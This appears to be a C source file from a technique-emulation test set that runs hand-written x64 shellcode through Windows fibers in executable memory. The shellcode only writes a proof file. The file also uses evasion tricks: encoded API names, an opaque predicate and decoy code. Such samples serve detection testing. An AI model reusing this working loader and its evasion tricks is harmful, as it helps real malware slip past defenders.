
#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

#define SAMPLE_ID      "g1_13_fiber_injection"
#define TECHNIQUE_NAME "FiberExecutionInjection"

#define OFFSET_STUB       0x000
#define OFFSET_PARAMS     0x100
#define OFFSET_FILEPATH   0x200
#define OFFSET_PROOFSTR   0x300

typedef struct _FIBER_PARAMS {
    UINT_PTR pfnCreateFileA;      // offset 0x00
    UINT_PTR pfnWriteFile;        // offset 0x08
    UINT_PTR pfnCloseHandle;      // offset 0x10
    UINT_PTR pfnSwitchToFiber;    // offset 0x18
    UINT_PTR pMainFiber;          // offset 0x20
    UINT_PTR pProofFilePath;      // offset 0x28
    UINT_PTR pProofString;        // offset 0x30
    DWORD    dwProofStringLen;    // offset 0x38
    DWORD    dwBytesWritten;      // offset 0x3C
    DWORD    dwStatus;            // offset 0x40
} FIBER_PARAMS;


static const unsigned char g_FiberStubX64[] = {
    0x53,                                            // push rbx
    0x56,                                            // push rsi
    0x48, 0x83, 0xEC, 0x48,                         // sub rsp, 0x48
    0x48, 0x89, 0xCB,                               // mov rbx, rcx
    0x48, 0x8B, 0x4B, 0x28,                         // mov rcx, [rbx + 0x28] (filePath)
    0xBA, 0x00, 0x00, 0x00, 0x40,                   // mov edx, 0x40000000 (GENERIC_WRITE)
    0x45, 0x31, 0xC0,                               // xor r8d, r8d (share = 0)
    0x45, 0x31, 0xC9,                               // xor r9d, r9d (sec = NULL)
    0xC7, 0x44, 0x24, 0x20, 0x02, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x20], 2 (CREATE_ALWAYS)
    0xC7, 0x44, 0x24, 0x28, 0x80, 0x00, 0x00, 0x00, // mov dword ptr [rsp + 0x28], 0x80 (NORMAL)
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x30], 0
    0xFF, 0x13,                                     // call [rbx] (pfnCreateFileA)
    0x48, 0x83, 0xF8, 0xFF,                         // cmp rax, -1
    0x74, 0x2D,                                     // je exit_fail (+0x2D bytes)
    0x48, 0x89, 0xC6,                               // mov rsi, rax (hFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0x48, 0x8B, 0x53, 0x30,                         // mov rdx, [rbx + 0x30] (proofStr)
    0x44, 0x8B, 0x43, 0x38,                         // mov r8d, [rbx + 0x38] (strLen)
    0x4C, 0x8D, 0x4B, 0x3C,                         // lea r9, [rbx + 0x3C] (&bytesWritten)
    0x48, 0xC7, 0x44, 0x24, 0x20, 0x00, 0x00, 0x00, 0x00, // mov qword ptr [rsp + 0x20], 0
    0xFF, 0x53, 0x08,                               // call [rbx + 0x08] (pfnWriteFile)
    0x48, 0x89, 0xF1,                               // mov rcx, rsi (hFile)
    0xFF, 0x53, 0x10,                               // call [rbx + 0x10] (pfnCloseHandle)
    0xC7, 0x43, 0x40, 0x00, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 0 (dwStatus = 0)
    0xEB, 0x07,                                     // jmp switch_back (+7 bytes)
    0xC7, 0x43, 0x40, 0x01, 0x00, 0x00, 0x00,       // mov dword ptr [rbx + 0x40], 1 (dwStatus = 1)
    0x48, 0x8B, 0x4B, 0x20,                         // mov rcx, [rbx + 0x20] (pMainFiber)
    0xFF, 0x53, 0x18,                               // call [rbx + 0x18] (pfnSwitchToFiber)
    0x48, 0x83, 0xC4, 0x48,                         // add rsp, 0x48
    0x5E,                                           // pop rsi
    0x5B,                                           // pop rbx
    0xC3                                            // ret
};

static int format_c1_proof_string(const char *sample_id, const char *technique, char *out_buf, size_t buf_size)
{
    SYSTEMTIME st;
    FILETIME ft;
    GetSystemTime(&st);
    SystemTimeToFileTime(&st, &ft);
    uint64_t wt = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t unix_ts = (wt - 116444736000000000ULL) / 10000000ULL;

    char chk_input[256];
    snprintf(chk_input, sizeof(chk_input), "%s|%llu", sample_id, (unsigned long long)unix_ts);
    uint32_t checksum = c1_crc32(chk_input, strlen(chk_input));

    return snprintf(out_buf, buf_size, "%s|%s|%llu|%08x\n",
                    sample_id, technique, (unsigned long long)unix_ts, checksum);
}

typedef LPVOID (WINAPI *pfn_VirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);

static void _native_workload_102(void) {
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }
}

int main(void)
{
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;

    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;

    _native_workload_102();

    /* NATIVE_DYNAMIC_API_RESOLVED */
    char s_k32[] = {0x6b, 0x65, 0x72, 0x6e, 0x65, 0x6c, 0x33, 0x32, 0x2e, 0x64, 0x6c, 0x6c, 0x00};
    HMODULE h_k32 = LoadLibraryA(s_k32);
    if (!h_k32) return 1;
    char s_VirtualAlloc[] = {0x56, 0x69, 0x72, 0x74, 0x75, 0x61, 0x6c, 0x41, 0x6c, 0x6c, 0x6f, 0x63, 0x00};
    pfn_VirtualAlloc_t pfn_VirtualAlloc = (pfn_VirtualAlloc_t)GetProcAddress(h_k32, s_VirtualAlloc);
    if (!pfn_VirtualAlloc) return 1;

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    HMODULE hKernel32 = GetModuleHandleA("kernel32.dll");
    if (!hKernel32) {
        fprintf(stderr, "[-] GetModuleHandleA(kernel32) failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }

    FIBER_PARAMS params;
    memset(&params, 0, sizeof(params));
    params.pfnCreateFileA   = (UINT_PTR)GetProcAddress(hKernel32, "CreateFileA");
    params.pfnWriteFile     = (UINT_PTR)GetProcAddress(hKernel32, "WriteFile");
    params.pfnCloseHandle   = (UINT_PTR)GetProcAddress(hKernel32, "CloseHandle");
    params.pfnSwitchToFiber = (UINT_PTR)GetProcAddress(hKernel32, "SwitchToFiber");

    if (!params.pfnCreateFileA || !params.pfnWriteFile ||
        !params.pfnCloseHandle || !params.pfnSwitchToFiber) {
        fprintf(stderr, "[-] Failed to resolve required Win32 APIs from kernel32\n");
        return EXIT_FAILURE;
    }

    char proofString[512];
    int proofLen = format_c1_proof_string(SAMPLE_ID, TECHNIQUE_NAME, proofString, sizeof(proofString));
    if (proofLen <= 0) {
        fprintf(stderr, "[-] Failed to format C1 proof string\n");
        return EXIT_FAILURE;
    }

    const char *proofPath = C1_PROOF_PATH;

    PVOID pMainFiber = ConvertThreadToFiber(NULL);
    if (!pMainFiber) {
        fprintf(stderr, "[-] ConvertThreadToFiber failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Converted main thread to primary fiber: %p\n", pMainFiber);

    const SIZE_T regionSize = 4096;
    LPVOID pAlloc = pfn_VirtualAlloc(
        NULL,
        regionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );
    if (!pAlloc) {
        fprintf(stderr, "[-] VirtualAlloc failed: %lu\n", GetLastError());
        return EXIT_FAILURE;
    }
    printf("[+] Allocated RWX memory region for Fiber shellcode: 0x%p\n", pAlloc);

    params.pMainFiber       = (UINT_PTR)pMainFiber;
    params.pProofFilePath   = (UINT_PTR)((BYTE *)pAlloc + OFFSET_FILEPATH);
    params.pProofString     = (UINT_PTR)((BYTE *)pAlloc + OFFSET_PROOFSTR);
    params.dwProofStringLen = (DWORD)proofLen;
    params.dwBytesWritten   = 0;
    params.dwStatus         = (DWORD)-1;

    memcpy((BYTE *)pAlloc + OFFSET_STUB, g_FiberStubX64, sizeof(g_FiberStubX64));
    memcpy((BYTE *)pAlloc + OFFSET_PARAMS, &params, sizeof(params));
    memcpy((BYTE *)pAlloc + OFFSET_FILEPATH, proofPath, strlen(proofPath) + 1);
    memcpy((BYTE *)pAlloc + OFFSET_PROOFSTR, proofString, proofLen + 1);

    FlushInstructionCache(GetCurrentProcess(), pAlloc, regionSize);

    PVOID pPayloadFiber = CreateFiber(
        0,
        (LPFIBER_START_ROUTINE)((BYTE *)pAlloc + OFFSET_STUB),
        (LPVOID)((BYTE *)pAlloc + OFFSET_PARAMS)
    );
    if (!pPayloadFiber) {
        fprintf(stderr, "[-] CreateFiber failed: %lu\n", GetLastError());
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }
    printf("[+] Created payload fiber at 0x%p executing shellcode at 0x%p\n",
           pPayloadFiber, (BYTE *)pAlloc + OFFSET_STUB);

    printf("[*] Switching execution context to injected shellcode fiber...\n");
    SwitchToFiber(pPayloadFiber);

    printf("[+] Execution safely returned to primary fiber from injected shellcode.\n");

    FIBER_PARAMS *pResult = (FIBER_PARAMS *)((BYTE *)pAlloc + OFFSET_PARAMS);
    if (pResult->dwStatus != 0) {
        fprintf(stderr, "[-] Injected fiber shellcode reported failure: status = %lu (bytes written: %lu)\n",
                pResult->dwStatus, pResult->dwBytesWritten);
        DeleteFiber(pPayloadFiber);
        VirtualFree(pAlloc, 0, MEM_RELEASE);
        return EXIT_FAILURE;
    }

    DeleteFiber(pPayloadFiber);
    VirtualFree(pAlloc, 0, MEM_RELEASE);

    printf("[+] Fiber execution injection completed successfully. Proof written entirely by injected shellcode.\n");
    return EXIT_SUCCESS;
}
